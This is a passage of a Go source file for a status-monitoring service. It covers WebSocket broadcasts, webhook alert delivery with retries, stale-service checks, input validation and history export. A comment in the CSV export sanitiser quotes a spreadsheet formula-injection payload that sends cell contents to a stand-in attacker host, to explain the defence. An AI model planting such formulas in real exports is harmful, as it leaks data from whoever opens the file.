		case <-ticker.C:
			c.conn.SetWriteDeadline(time.Now().Add(wsWriteWait))
			if err := c.conn.WriteMessage(websocket.PingMessage, nil); err != nil {
				return
			}
		}
	}
}

func (c *wsClient) readPump(hub *wsHub) {
	defer func() {
		hub.unregister(c)
		c.conn.Close()
	}()
	c.conn.SetReadDeadline(time.Now().Add(wsPongWait))
	c.conn.SetPongHandler(func(string) error {
		c.conn.SetReadDeadline(time.Now().Add(wsPongWait))
		return nil
	})
	for {
		// Clients don't send anything meaningful; we only read to detect
		// disconnects and process control frames (pong/close).
		if _, _, err := c.conn.ReadMessage(); err != nil {
			return
		}
	}
}

// handleWS handles GET /ws (and /api/public/ws) by upgrading the connection
// and registering it with the hub.
func handleWS(hub *wsHub) http.HandlerFunc {
	return func(w http.ResponseWriter, r *http.Request) {
		conn, err := wsUpgrader.Upgrade(w, r, nil)
		if err != nil {
			log.Printf("ws upgrade error: %v", err)
			return
		}
		// gorilla's read limit is opt-in and defaults to unlimited, and
		// ReadMessage buffers a whole message before returning — so without
		// this an anonymous client on /api/public/ws could stream continuation
		// frames until the process was OOM-killed. Clients send nothing but
		// control frames (see readPump), and control frames are exempt from
		// the limit, so 512 is generous.
		conn.SetReadLimit(512)
		client := &wsClient{conn: conn, send: make(chan []byte, 16)}
		hub.register(client)
		go client.writePump()
		go client.readPump(hub)
	}
}

// wsMessage is the envelope broadcast to connected dashboards.
type wsMessage struct {
	Type    string         `json:"type"`
	Service ServiceSummary `json:"service"`
}

// wsHeartbeatMessage is a lightweight per-check delta broadcast alongside
// wsMessage's fuller "status_update", so the frontend can slide a new block
// into a service's live heartbeat bar without waiting on or re-parsing the
// full ServiceSummary.
type wsHeartbeatMessage struct {
	Type        string        `json:"type"`
	ServiceName string        `json:"service_name"`
	Status      string        `json:"status"`
	Timestamp   string        `json:"timestamp"`
	UptimePct   float64       `json:"uptime_pct"`
	NewBeat     HeartbeatBeat `json:"new_beat"`
}

// wsPublicService is the reduced view broadcast on /api/public/ws. It mirrors
// what GET /api/public/services already returns for the public /status page,
// minus the heartbeat history that page never renders (the trend container is
// hide-public). It is spelled out field by field rather than reusing
// ServiceSummary so that anything added to the gated feed has to be added here
// deliberately before it reaches anonymous listeners.
type wsPublicService struct {
	ServiceName   string  `json:"service_name"`
	Status        string  `json:"status"`
	Message       string  `json:"message"`
	Timestamp     string  `json:"timestamp"`
	LastSeen      string  `json:"last_seen"`
	Stale         bool    `json:"stale"`
	Maintenance   bool    `json:"maintenance"`
	GroupName     string  `json:"group_name"`
	Uptime7d      float64 `json:"uptime_7d"`
	Uptime30d     float64 `json:"uptime_30d"`
	UptimePercent float64 `json:"uptime_percent"`
	MonitorType   string  `json:"monitor_type"`
	Source        string  `json:"source"`
}

type wsPublicMessage struct {
	Type    string          `json:"type"`
	Service wsPublicService `json:"service"`
}

func publicViewOf(s ServiceSummary) wsPublicService {
	return wsPublicService{
		ServiceName:   s.ServiceName,
		Status:        s.Status,
		Message:       s.Message,
		Timestamp:     s.Timestamp,
		LastSeen:      s.LastSeen,
		Stale:         s.Stale,
		Maintenance:   s.Maintenance,
		GroupName:     s.GroupName,
		Uptime7d:      s.Uptime7d,
		Uptime30d:     s.Uptime30d,
		UptimePercent: s.UptimePercent,
		MonitorType:   s.MonitorType,
		Source:        s.Source,
	}
}

// buildServiceSummary assembles the same shape returned by GET /api/services
// for a single service, for use in WebSocket broadcasts.
func buildServiceSummary(db *sql.DB, cfg *Config, name string) (ServiceSummary, bool) {
	var s ServiceSummary
	var msg sql.NullString
	err := db.QueryRow(`
SELECT s.service_name, s.status, s.message, s.timestamp, COALESCE(g.group_name, ''), COALESCE(m.monitor_type, '')
FROM status_events s
LEFT JOIN service_groups g ON s.service_name = g.service_name
LEFT JOIN active_monitors m ON s.service_name = m.service_name AND m.enabled = 1
WHERE s.service_name = ?
ORDER BY s.id DESC LIMIT 1`, name).Scan(&s.ServiceName, &s.Status, &msg, &s.Timestamp, &s.GroupName, &s.MonitorType)
	if err != nil {
		return s, false
	}
	if msg.Valid {
		s.Message = msg.String
	}
	s.LastSeen = s.Timestamp

	if t, err := time.Parse(time.RFC3339, s.Timestamp); err == nil && time.Since(t).Hours() > float64(cfg.StaleHours) {
		s.Stale = true
	}

	var maint int
	db.QueryRow("SELECT enabled FROM service_maintenance WHERE service_name = ?", name).Scan(&maint)
	s.Maintenance = maint == 1

	up7, up30 := getCachedOrComputeServiceMetrics(db, name)
	s.Uptime7d = up7
	s.Uptime30d = up30
	s.History = fetchRecentBeats(db, name, 30)
	// UptimePercent is the heartbeat-window ratio (up / non-empty beats over
	// the last 30 checks), not the 30-day average. It is what the card's
	// heartbeat header shows; uptime_7d / uptime_30d keep their old meaning.
	s.UptimePercent = windowUptimePct(s.History)
	s.Source = serviceSource(s.ServiceName, s.MonitorType)

	return s, true
}

// broadcastServiceUpdate builds the current summary for a service and pushes
// it to all connected WebSocket clients. Intended to be called via `go`
// from request handlers so it never adds latency to the caller.
func broadcastServiceUpdate(hub *wsHub, db *sql.DB, cfg *Config, name string) {
	summary, ok := buildServiceSummary(db, cfg, name)
	if !ok {
		return
	}

	// Broadcast the lightweight heartbeat delta first: the frontend uses it
	// to slide the new beat into the live heartbeat bar and records a
	// DOM-derived fingerprint before the fuller status_update below arrives,
	// so the two updates converge without double-shifting the bar.
	if len(summary.History) > 0 {
		heartbeat := wsHeartbeatMessage{
			Type:        "heartbeat",
			ServiceName: summary.ServiceName,
			Status:      summary.Status,
			Timestamp:   summary.Timestamp,
			UptimePct:   summary.UptimePercent,
			NewBeat:     summary.History[len(summary.History)-1],
		}
		if body, err := json.Marshal(heartbeat); err != nil {
			log.Printf("ws: failed to marshal heartbeat message: %v", err)
		} else {
			hub.broadcast(body)
		}
	}

	body, err := json.Marshal(wsMessage{Type: "status_update", Service: summary})
	if err != nil {
		log.Printf("ws: failed to marshal broadcast message: %v", err)
		return
	}
	hub.broadcast(body)

	// The anonymous socket gets the reduced envelope only, and no heartbeat
	// delta at all — the public page has no heartbeat bar to slide it into.
	if hub.public != nil {
		pubBody, err := json.Marshal(wsPublicMessage{
			Type:    "status_update",
			Service: publicViewOf(summary),
		})
		if err != nil {
			log.Printf("ws: failed to marshal public broadcast message: %v", err)
			return
		}
		hub.public.broadcast(pubBody)
	}
}

// ---------------------------------------------------------------------------
// Background workers & Webhooks
// ---------------------------------------------------------------------------

// getEffectiveWebhookURL retrieves the configured webhook URL for a channel from the DB,
// falling back to environment variables if not set in DB.
func getEffectiveWebhookURL(db *sql.DB, cfg *Config, channel string) (string, string) {
	if db != nil {
		var dbURL string
		err := db.QueryRow("SELECT url FROM webhook_configs WHERE channel = ?", channel).Scan(&dbURL)
		if err == nil && strings.TrimSpace(dbURL) != "" {
			return strings.TrimSpace(dbURL), "db"
		}
	}
	switch channel {
	case "discord":
		if cfg.WebhookDiscord != "" {
			return cfg.WebhookDiscord, "env"
		}
	case "telegram":
		if cfg.WebhookTelegram != "" {
			return cfg.WebhookTelegram, "env"
		}
	case "gotify":
		if cfg.WebhookGotify != "" {
			return cfg.WebhookGotify, "env"
		}
	case "generic":
		if cfg.WebhookGeneric != "" {
			return cfg.WebhookGeneric, "env"
		}
	}
	return "", "none"
}

// webhookJob is one outbound delivery attempt queued for a worker.
type webhookJob struct {
	channel   string
	url       string
	payload   []byte
	service   string
	oldStatus string
	newStatus string
}

// webhookDispatcher runs a bounded pool of goroutines that perform outbound
// webhook HTTP calls, so a slow or unreachable endpoint can never block status
// ingestion. Every job ends in exactly one webhook_deliveries row, so failures
// are visible instead of silently swallowed.
//
// One queue per channel, not one shared queue. With a single queue, a Discord
// endpoint that had gone away filled all 256 slots with jobs waiting on a 10s
// timeout, and Telegram and Gotify alerts — endpoints that were perfectly
// healthy — were dropped behind it. Channels fail independently, so they
// queue independently.
type webhookDispatcher struct {
	// queues is keyed by channel and never written after construction, so it
	// needs no lock.
	queues map[string]chan webhookJob
	client *http.Client
	db     *sql.DB
}

// webhookQueueSize is per channel now, not shared across all of them.
const webhookQueueSize = 256

// webhookRetryBackoff is the wait before each retry; its length sets how many
// retries there are. Deliveries are alerts, so this is deliberately short —
// an alert that arrives two minutes late is not much better than one that
// never arrives, and the delivery row records the failure either way.
var webhookRetryBackoff = []time.Duration{2 * time.Second, 6 * time.Second}

// newWebhookDispatcher starts workers per channel. Keep workers at 1 unless
// ordering genuinely does not matter: alerts on a channel are delivered in the
// order they were enqueued only while one goroutine drains that queue.
func newWebhookDispatcher(db *sql.DB, workersPerChannel int) *webhookDispatcher {
	if workersPerChannel < 1 {
		workersPerChannel = 1
	}
	d := &webhookDispatcher{
		queues: make(map[string]chan webhookJob, len(alertChannels)),
		client: &http.Client{Timeout: 10 * time.Second},
		db:     db,
	}
	for channel := range alertChannels {
		q := make(chan webhookJob, webhookQueueSize)
		d.queues[channel] = q
		for i := 0; i < workersPerChannel; i++ {
			go d.worker(q)
		}
	}
	return d
}

func (d *webhookDispatcher) worker(jobs chan webhookJob) {
	for job := range jobs {
		d.deliver(job)
	}
}

// retryableStatus reports whether an HTTP status is worth trying again.
//
// A 4xx other than 429 means the request itself is wrong — a revoked Discord
// webhook, a deleted Telegram chat, a bad Gotify token. Retrying that produces
// three identical rejections instead of one, and delays every alert queued
// behind it on the same channel.
func retryableStatus(code int) bool {
	return code == http.StatusTooManyRequests || code >= 500
}

// deliver performs one job, retrying transport failures and 5xx/429 responses
// with a backoff. Records exactly one delivery row: the final outcome.
func (d *webhookDispatcher) deliver(job webhookJob) {
	var (
		success    bool
		httpStatus int
		errMsg     string
		attempts   int
	)

	for attempt := 0; attempt <= len(webhookRetryBackoff); attempt++ {
		attempts = attempt + 1
		// A fresh reader each attempt: the previous one is drained.
		resp, err := d.client.Post(job.url, "application/json", bytes.NewReader(job.payload))
		if err != nil {
			httpStatus = 0
			errMsg = redactURLError(err)
			log.Printf("webhook dispatch failed: channel=%s service=%s attempt=%d err=%s",
				job.channel, job.service, attempts, errMsg)
		} else {
			httpStatus = resp.StatusCode
			// The body is drained rather than just closed so the connection
			// returns to the keep-alive pool instead of being torn down —
			// which matters once a channel retries against the same host.
			_, _ = io.Copy(io.Discard, io.LimitReader(resp.Body, 4096))
			resp.Body.Close()
			if resp.StatusCode < 400 {
				success = true
				errMsg = ""
				break
			}
			errMsg = fmt.Sprintf("http %d", resp.StatusCode)
			log.Printf("webhook dispatch non-2xx: channel=%s service=%s attempt=%d status=%d",
				job.channel, job.service, attempts, resp.StatusCode)
			if !retryableStatus(resp.StatusCode) {
				break
			}
		}
		if attempt < len(webhookRetryBackoff) {
			time.Sleep(webhookRetryBackoff[attempt])
		}
	}

	if !success && attempts > 1 {
		errMsg = fmt.Sprintf("%s (after %d attempts)", errMsg, attempts)
	}
	d.recordDelivery(job, success, httpStatus, errMsg)
}

// enqueue submits a job without blocking the caller. If that channel's queue
// is full (a sustained outage on that endpoint), the job is dropped and logged
// rather than backing up ingestion — and only that channel is affected.
func (d *webhookDispatcher) enqueue(job webhookJob) {
	q, ok := d.queues[job.channel]
	if !ok {
		// dispatchWebhooks only ever produces channels from alertChannels, so
		// this means a channel was added to one and not the other.
		log.Printf("webhook enqueue: no queue for channel %q, dropping job for %s", job.channel, job.service)
		d.recordDelivery(job, false, 0, "unknown channel")
		return
	}
	select {
	case q <- job:
	default:
		log.Printf("webhook queue full for channel %s, dropping job: service=%s", job.channel, job.service)
		d.recordDelivery(job, false, 0, "delivery queue full, job dropped")
	}
}

// redactURLError renders a transport error without the URL it was reaching for.
//
// A webhook URL *is* the credential — a Discord webhook path and a Telegram
// bot token are both secrets, which is why GET /api/webhooks is admin-only and
// config export redacts them by default. But net/url formats *url.Error as
//
//	Post "https://discord.com/api/webhooks/<id>/<token>": dial tcp: ...
//
// so every failed delivery wrote the full secret into webhook_deliveries.error
// and the process log — and that column is served by GET /api/activity and
// GET /api/webhooks/deliveries. Keep the operation and the cause, drop the URL.
func redactURLError(err error) string {
	var ue *url.Error
	if errors.As(err, &ue) {
		return ue.Op + " " + ue.Err.Error()
	}
	return err.Error()
}

func (d *webhookDispatcher) recordDelivery(job webhookJob, success bool, httpStatus int, errMsg string) {
	successInt := 0
	if success {
		successInt = 1
	}
	_, err := d.db.Exec(
		`INSERT INTO webhook_deliveries (channel, service_name, old_status, new_status, success, http_status, error, created_at)
		 VALUES (?, ?, ?, ?, ?, ?, ?, ?)`,
		job.channel, job.service, job.oldStatus, job.newStatus, successInt, httpStatus, errMsg, time.Now().UTC().Format(time.RFC3339))
	if err != nil {
		log.Printf("failed to record webhook delivery: %v", err)
	}
}

// dispatchWebhooks enqueues one delivery job per configured channel. It
// returns immediately — actual HTTP calls happen on worker goroutines.
// discordEmbed and discordEmbedField mirror the subset of Discord's webhook
// embed schema Lantern uses for status-change alerts.
type discordEmbed struct {
	Title     string              `json:"title"`
	Color     int                 `json:"color"`
	Fields    []discordEmbedField `json:"fields"`
	Timestamp string              `json:"timestamp"`
}

type discordEmbedField struct {
	Name   string `json:"name"`
	Value  string `json:"value"`
	Inline bool   `json:"inline"`
}

// discordColorForStatus mirrors the dashboard's own status colors
// (--up/--down/--degraded/--unknown in static/index.html) so alerts read
// consistently with the UI.
func discordColorForStatus(status string) int {
	switch status {
	case "up":
		return 0x10b981
	case "down":
		return 0xf43f5e
	case "degraded":
		return 0xf59e0b
	default:
		return 0x64748b
	}
}

// buildDiscordEmbedPayload builds a structured, color-coded embed instead
// of a plain-text content string, so a status change is scannable at a
// glance in Discord.
func buildDiscordEmbedPayload(service, oldStatus, newStatus, message string) []byte {
	title := "Service Status Change"
	switch newStatus {
	case "up":
		title = "✅ Service Recovered"
	case "down":
		title = "🔴 Service Down"
	case "degraded":
		title = "🟡 Service Degraded"
	}
	if message == "" {
		message = "—"
	}
	embed := discordEmbed{
		Title: title,
		Color: discordColorForStatus(newStatus),
		Fields: []discordEmbedField{
			{Name: "Service", Value: service, Inline: true},
			{Name: "Status", Value: fmt.Sprintf("%s → %s", strings.ToUpper(oldStatus), strings.ToUpper(newStatus)), Inline: true},
			{Name: "Message", Value: message, Inline: false},
		},
		Timestamp: time.Now().UTC().Format(time.RFC3339),
	}
	body, _ := json.Marshal(map[string]any{"embeds": []discordEmbed{embed}})
	return body
}

func dispatchWebhooks(dispatcher *webhookDispatcher, db *sql.DB, cfg *Config, service, oldStatus, newStatus, message string) {
	text := fmt.Sprintf("Service %s changed from %s to %s. %s", service, oldStatus, newStatus, message)

	// A service may route its alerts to a subset of channels. An empty route
	// means every configured channel, which is what happened before routing
	// existed — so this is inert until someone opts a service in.
	route := alertRouteFor(db, service)

	if discordURL, _ := getEffectiveWebhookURL(db, cfg, "discord"); discordURL != "" && channelAllowed(route, "discord") {
		body := buildDiscordEmbedPayload(service, oldStatus, newStatus, message)
		dispatcher.enqueue(webhookJob{channel: "discord", url: discordURL, payload: body, service: service, oldStatus: oldStatus, newStatus: newStatus})
	}
	if telegramURL, _ := getEffectiveWebhookURL(db, cfg, "telegram"); telegramURL != "" && channelAllowed(route, "telegram") {
		body, _ := json.Marshal(map[string]string{"text": text})
		dispatcher.enqueue(webhookJob{channel: "telegram", url: telegramURL, payload: body, service: service, oldStatus: oldStatus, newStatus: newStatus})
	}
	if gotifyURL, _ := getEffectiveWebhookURL(db, cfg, "gotify"); gotifyURL != "" && channelAllowed(route, "gotify") {
		body, _ := json.Marshal(map[string]string{"title": "Lantern Alert", "message": text})
		dispatcher.enqueue(webhookJob{channel: "gotify", url: gotifyURL, payload: body, service: service, oldStatus: oldStatus, newStatus: newStatus})
	}
	if genericURL, _ := getEffectiveWebhookURL(db, cfg, "generic"); genericURL != "" && channelAllowed(route, "generic") {
		body, _ := json.Marshal(map[string]string{"service": service, "old": oldStatus, "new": newStatus, "message": message})
		dispatcher.enqueue(webhookJob{channel: "generic", url: genericURL, payload: body, service: service, oldStatus: oldStatus, newStatus: newStatus})
	}
}

func runStaleChecker(db *sql.DB, cfg *Config, dispatcher *webhookDispatcher, hub *wsHub) {
	ticker := time.NewTicker(1 * time.Minute)
	defer ticker.Stop()
	type latest struct{ name, status, ts string }

	for range ticker.C {
		rows, err := db.Query(`
SELECT service_name, status, timestamp
FROM status_events
WHERE id IN (SELECT MAX(id) FROM status_events GROUP BY service_name)
`)
		if err != nil {
			continue
		}

		// Drain fully before doing anything else. This loop used to issue a
		// maintenance lookup — and then a whole ingest, with its own writes —
		// while the outer rows cursor was still open, holding one pooled
		// connection and demanding a second. That is exactly the shape that
		// deadlocks against a bounded pool.
		var svcs []latest
		for rows.Next() {
			var l latest
			if err := rows.Scan(&l.name, &l.status, &l.ts); err != nil {
				continue
			}
			svcs = append(svcs, l)
		}
		rows.Close()

		for _, l := range svcs {
			var maint int
			db.QueryRow("SELECT enabled FROM service_maintenance WHERE service_name = ?", l.name).Scan(&maint)
			if maint == 1 || l.status == "down" || l.status == "stale" {
				continue
			}
			t, err := time.Parse(time.RFC3339, l.ts)
			if err == nil && time.Since(t).Hours() > float64(cfg.StaleHours) {
				ingestStatusEvent(db, cfg, dispatcher, hub, l.name, "down", "Service missed heartbeat timeout", time.Now().UTC(), 0)
			}
		}
	}
}

// ---------------------------------------------------------------------------
// Helper utilities
// ---------------------------------------------------------------------------

// writeJSON encodes v as JSON and writes it to w with the given status code.
func writeJSON(w http.ResponseWriter, code int, v any) {
	w.Header().Set("Content-Type", "application/json")
	w.WriteHeader(code)
	if err := json.NewEncoder(w).Encode(v); err != nil {
		log.Printf("writeJSON encode error: %v", err)
	}
}

// writeError writes a JSON error response.
func writeError(w http.ResponseWriter, code int, msg string) {
	writeJSON(w, code, map[string]string{"error": msg})
}

// parseTimestamp parses an optional RFC 3339 timestamp string, defaulting to now.
// parseTimestamp reads a client-supplied RFC 3339 timestamp, falling back to
// now when it is absent, unparseable, or not plausibly a check time.
//
// A future timestamp is rejected rather than stored: runStaleChecker compares
// the newest event against now, so a push client reporting the year 9999 — by
// accident or otherwise — marked its service permanently fresh and permanently
// counted in the uptime windows, with no way to age out. A small forward
// allowance absorbs ordinary clock skew between the reporter and the server.
const maxClockSkew = 5 * time.Minute

func parseTimestamp(ts string) time.Time {
	now := time.Now().UTC()
	if ts == "" {
		return now
	}
	t, err := time.Parse(time.RFC3339, ts)
	if err != nil {
		return now
	}
	if t.UTC().After(now.Add(maxClockSkew)) {
		return now
	}
	return t.UTC()
}

// ---------------------------------------------------------------------------
// Handlers
// ---------------------------------------------------------------------------

// decodeJSONBody reads a size-capped JSON request body into dst.
//
// It returns false once it has already written the response, so callers just
// `return`. Every write route now answers a malformed or oversized body with
// the same 400 and the same error string; previously each endpoint invented its
// own wording ("invalid JSON body", "invalid json payload", "invalid json"),
// which a client had to special-case per route to distinguish from a real
// validation failure.
//
// MaxBytesReader also caps the read itself, so an oversized body is refused
// while streaming rather than after being buffered.
func decodeJSONBody(w http.ResponseWriter, r *http.Request, limit int64, dst any) bool {
	if err := json.NewDecoder(http.MaxBytesReader(w, r.Body, limit)).Decode(dst); err != nil {
		writeError(w, http.StatusBadRequest, "payload too large or invalid json")
		return false
	}
	return true
}

// Request body ceilings. Only the auth endpoints had one, so every other write
// route would read an arbitrarily large body into memory — and, for
// diagnostics, straight into SQLite.
const (
	maxStatusBody      = 64 << 10 // 64 KiB
	maxDiagnosticsBody = 1 << 20  // 1 MiB — diagnostic runs carry log dumps
	maxConfigBody      = 4 << 10  // 4 KiB — webhook, group, maintenance, monitor
	maxImportBody      = 1 << 20  // 1 MiB — a whole installation's configuration
)

// handlePostStatus handles POST /api/status.
// maxServiceNameLen bounds a service name. Generous — a Compose project plus
// service plus replica index is comfortably under it — but bounded, because
// the name is a primary key in nine tables, a path segment in the API, a label
// in the Prometheus export, and the text on a badge.
const maxServiceNameLen = 128

// validateServiceName rejects names that would break something downstream.
//
// POST /api/status creates a service by naming it, and nothing checked the
// name: a slash made /api/services/{name}/... unroutable so the service could
// never be edited or deleted again, a control character corrupted the
// Prometheus export and the SVG badge, and an unbounded name meant an
// unbounded row in every service-scoped table.
func validateServiceName(name string) error {
	name = strings.TrimSpace(name)
	if name == "" {
		return errors.New("service_name is required")
	}
	if len(name) > maxServiceNameLen {
		return fmt.Errorf("service_name must be %d characters or fewer", maxServiceNameLen)
	}
	if strings.ContainsAny(name, "/\\") {
		return errors.New("service_name may not contain a slash: it is used as a URL path segment")
	}
	for _, r := range name {
		if r < 0x20 || r == 0x7f {
			return errors.New("service_name may not contain control characters")
		}
	}
	return nil
}

func handlePostStatus(db *sql.DB, cfg *Config, dispatcher *webhookDispatcher, hub *wsHub) http.HandlerFunc {
	return func(w http.ResponseWriter, r *http.Request) {
		var req StatusEventRequest
		if !decodeJSONBody(w, r, maxStatusBody, &req) {
			return
		}

		req.ServiceName = strings.TrimSpace(req.ServiceName)
		req.Status = strings.TrimSpace(strings.ToLower(req.Status))

		if err := validateServiceName(req.ServiceName); err != nil {
			writeError(w, http.StatusBadRequest, err.Error())
			return
		}
		if !validStatuses[req.Status] {
			writeError(w, http.StatusBadRequest, "status must be one of: up, down, degraded, unknown")
			return
		}

		ts := parseTimestamp(req.Timestamp)

		scopedSvc := r.Context().Value(scopedServiceKey)
		if scopedSvc != nil && scopedSvc.(string) != req.ServiceName {
			writeError(w, http.StatusForbidden, "token not scoped for this service")
			return
		}

		if req.GroupName != "" {
			_, _ = db.Exec(`INSERT INTO service_groups (service_name, group_name, updated_at) VALUES (?, ?, CURRENT_TIMESTAMP)
				ON CONFLICT(service_name) DO UPDATE SET group_name = excluded.group_name, updated_at = CURRENT_TIMESTAMP`,
				req.ServiceName, strings.TrimSpace(req.GroupName))
		}

		// Apply an optional maintenance toggle before ingesting the status
		// event, so ingestStatusEvent's own maintenance check (which
		// suppresses webhook dispatch while in maintenance) sees the
		// up-to-date state for this same request.
		if req.Maintenance != nil {
			setMaintenanceState(db, req.ServiceName, *req.Maintenance, "")
		}

		// A reporter may omit latency entirely; treat nil and negative as 0 so a
		// bad client can never write a nonsense duration into the beat.
		var latencyMs int64
		if req.LatencyMs != nil && *req.LatencyMs > 0 {
			latencyMs = *req.LatencyMs
		}
		id, err := ingestStatusEvent(db, cfg, dispatcher, hub, req.ServiceName, req.Status, req.Message, ts, latencyMs)
		if err != nil {
			log.Printf("handlePostStatus db error: %v", err)
			writeError(w, http.StatusInternalServerError, "database error")
			return
		}

		writeJSON(w, http.StatusCreated, map[string]int64{"id": id})
	}
}

// ingestStatusEvent is the single write path for every status change,
// whether it arrives via POST /api/status (push) or an active monitor check
// (Phase 2). Both sources land in the same status_events table, so uptime %,
// incidents, and the history graph work identically regardless of origin.
func ingestStatusEvent(db *sql.DB, cfg *Config, dispatcher *webhookDispatcher, hub *wsHub, serviceName, status, message string, ts time.Time, latencyMs int64) (int64, error) {
	prev1, prev2 := fetchPrevTwoStatuses(db, serviceName)

	result, err := db.Exec(
		`INSERT INTO status_events (service_name, status, message, timestamp, latency_ms) VALUES (?, ?, ?, ?, ?)`,
		serviceName, status, message, ts.Format(time.RFC3339), latencyMs,
	)
	if err != nil {
		return 0, err
	}
	id, _ := result.LastInsertId()

	var maint int
	db.QueryRow("SELECT enabled FROM service_maintenance WHERE service_name = ?", serviceName).Scan(&maint)
	if maint == 0 {
		if fire, kind := shouldNotify(prev2, prev1, status); fire {
			// Quiet hours sit alongside per-service maintenance: same
			// suppression, but time-scheduled and global rather than manual
			// and per-service. "mute" drops the notification the same way
			// maintenance does; "digest" queues it for one combined message
			// once the window closes (see flushDigestIfDue).
			if active, mode := quietHoursActive(db, time.Now()); active {
				if mode == "digest" {
					queueDigestEvent(db, serviceName, prev1, status, message, ts)
				}
			} else if kind == "down" && func() bool {
				down, parent := downstreamOfOutage(db, serviceName)
				if down {
					log.Printf("suppressing down alert for %s: its parent %s is already down", serviceName, parent)
				}
				return down
			}() {
				// An ancestor is already down and has already alerted. The
				// child's own outage is a consequence, not news — it still
				// records, still shows red, still counts against its uptime.
				// See dependencies.go.
			} else if kind == "recovery" && downEdgeWasMuted(db, serviceName) {
				// The outage this recovers from was muted, so announcing the
				// recovery on its own would be the operator's only word on the
				// whole episode: a "✅ Recovered" for something they were never
				// told had broken.
				log.Printf("suppressing recovery notice for %s: its outage alert was muted by quiet hours", serviceName)
			} else {
				dispatchWebhooks(dispatcher, db, cfg, serviceName, prev1, status, message)
			}
		}
	}

	invalidateServiceMetricsCache(serviceName)
	go broadcastServiceUpdate(hub, db, cfg, serviceName)

	return id, nil
}

// metricsFanout caps how many services have their metrics computed at once.
const metricsFanout = 8

// handleGetServices handles GET /api/services.
// Returns the most recent status event for every known service.
func handleGetServices(db *sql.DB, cfg *Config) http.HandlerFunc {
	return func(w http.ResponseWriter, r *http.Request) {
		// Single joined query: service_groups, service_maintenance, and
		// active_monitors are all resolved here instead of a per-row
		// maintenance lookup in the loop (was N+1 — one extra query per
		// service on every dashboard poll).
		rows, err := db.Query(`
SELECT s.service_name, s.status, s.message, s.timestamp,
       COALESCE(g.group_name, ''),
       COALESCE(m.monitor_type, ''),
       COALESCE(sm.enabled, 0)
FROM status_events s
LEFT JOIN service_groups g ON s.service_name = g.service_name
LEFT JOIN active_monitors m ON s.service_name = m.service_name AND m.enabled = 1
LEFT JOIN service_maintenance sm ON s.service_name = sm.service_name
WHERE s.id IN (
    SELECT MAX(id) FROM status_events GROUP BY service_name
)
ORDER BY s.service_name ASC;`)
		if err != nil {
			log.Printf("handleGetServices db error: %v", err)
			writeError(w, http.StatusInternalServerError, "database error")
			return
		}
		defer rows.Close()

		services := []ServiceSummary{}

		for rows.Next() {
			var s ServiceSummary
			var msg sql.NullString
			var maint int
			if err := rows.Scan(&s.ServiceName, &s.Status, &msg, &s.Timestamp, &s.GroupName, &s.MonitorType, &maint); err != nil {
				continue
			}
			if msg.Valid {
				s.Message = msg.String
			}
			s.LastSeen = s.Timestamp
			s.Maintenance = maint == 1
			s.Source = serviceSource(s.ServiceName, s.MonitorType)

			// Calculate Stale
			t, err := time.Parse(time.RFC3339, s.Timestamp)
			if err == nil && time.Since(t).Hours() > float64(cfg.StaleHours) {
				s.Stale = true
			}

			services = append(services, s)
		}

		if err := rows.Err(); err != nil {
			log.Printf("handleGetServices rows error: %v", err)
		}

		// Compute metrics concurrently, but bounded. One goroutine per service
		// was fine for a dozen containers and unbounded for a host running
		// hundreds — each one wanting its own pooled DB connection, against a
		// pool that is now deliberately small. The semaphore is acquired before
		// the goroutine starts so the excess waits here rather than piling up.
		sem := make(chan struct{}, metricsFanout)
		var wg sync.WaitGroup
		for i := range services {
			wg.Add(1)
			sem <- struct{}{}
			go func(idx int) {
				defer wg.Done()
				defer func() { <-sem }()
				up7, up30 := getCachedOrComputeServiceMetrics(db, services[idx].ServiceName)
				services[idx].Uptime7d = up7
				services[idx].Uptime30d = up30
				services[idx].History = fetchRecentBeats(db, services[idx].ServiceName, 30)
				services[idx].UptimePercent = windowUptimePct(services[idx].History)
			}(i)
		}
		wg.Wait()

		writeJSON(w, http.StatusOK, services)
	}
}

// handleGetServiceHistory handles GET /api/services/{name}/history.
func handleGetServiceHistory(db *sql.DB) http.HandlerFunc {
	return func(w http.ResponseWriter, r *http.Request) {
		vars := mux.Vars(r)
		name := vars["name"]

		limit := 100
		offset := 0
		if v := r.URL.Query().Get("limit"); v != "" {
			if n, err := strconv.Atoi(v); err == nil && n > 0 {
				limit = n
			}
		}
		if limit > 500 {
			limit = 500
		}
		if v := r.URL.Query().Get("offset"); v != "" {
			if n, err := strconv.Atoi(v); err == nil && n >= 0 {
				offset = n
			}
		}

		rows, err := db.Query(`
SELECT id, status, message, timestamp, COALESCE(latency_ms, 0)
FROM status_events
WHERE service_name = ?
ORDER BY timestamp DESC, id DESC
LIMIT ? OFFSET ?`, name, limit, offset)
		if err != nil {
			log.Printf("handleGetServiceHistory db error: %v", err)
			writeError(w, http.StatusInternalServerError, "database error")
			return
		}
		defer rows.Close()

		events := []StatusEvent{}
		for rows.Next() {
			var e StatusEvent
			var msg sql.NullString
			if err := rows.Scan(&e.ID, &e.Status, &msg, &e.Timestamp, &e.LatencyMs); err != nil {
				log.Printf("handleGetServiceHistory scan error: %v", err)
				continue
			}
			if msg.Valid {
				e.Message = msg.String
			}
			events = append(events, e)
		}
		if err := rows.Err(); err != nil {
			log.Printf("handleGetServiceHistory rows error: %v", err)
		}

		writeJSON(w, http.StatusOK, ServiceHistoryResponse{
			ServiceName: name,
			Events:      events,
		})
	}
}

// csvSafe neutralises a spreadsheet formula in an exported cell.
//
// A status message is whatever the reporter sent to POST /api/status, and
// Excel, LibreOffice and Sheets all execute a cell beginning =, +, - or @ on
// open — so a pushed message of `=HYPERLINK("http://evil/"&A1)` runs on the
// operator's machine when they open their own export. Prefixing a tab stops
// the formula parser while leaving the text readable.
func csvSafe(s string) string {
	if s == "" {
		return s
	}
	switch s[0] {
	case '=', '+', '-', '@', '\t', '\r':
		return "\t" + s
	}
	return s
}

// handleExportServiceHistory handles GET /api/services/{name}/export.
// Streams the full retained status_events history for one service as a
// downloadable CSV or JSON file.
func handleExportServiceHistory(db *sql.DB) http.HandlerFunc {
	return func(w http.ResponseWriter, r *http.Request) {
		name := mux.Vars(r)["name"]
		format := strings.ToLower(strings.TrimSpace(r.URL.Query().Get("format")))
		if format == "" {
			format = "json"
		}
		if format != "csv" && format != "json" {
			writeError(w, http.StatusBadRequest, "format must be csv or json")
			return
		}

		rows, err := db.Query(`SELECT id, status, COALESCE(message,''), timestamp FROM status_events WHERE service_name = ? ORDER BY timestamp ASC, id ASC`, name)
		if err != nil {
			log.Printf("handleExportServiceHistory db error: %v", err)
			writeError(w, http.StatusInternalServerError, "database error")
			return
		}
		defer rows.Close()

		safeName := strings.Map(func(r rune) rune {
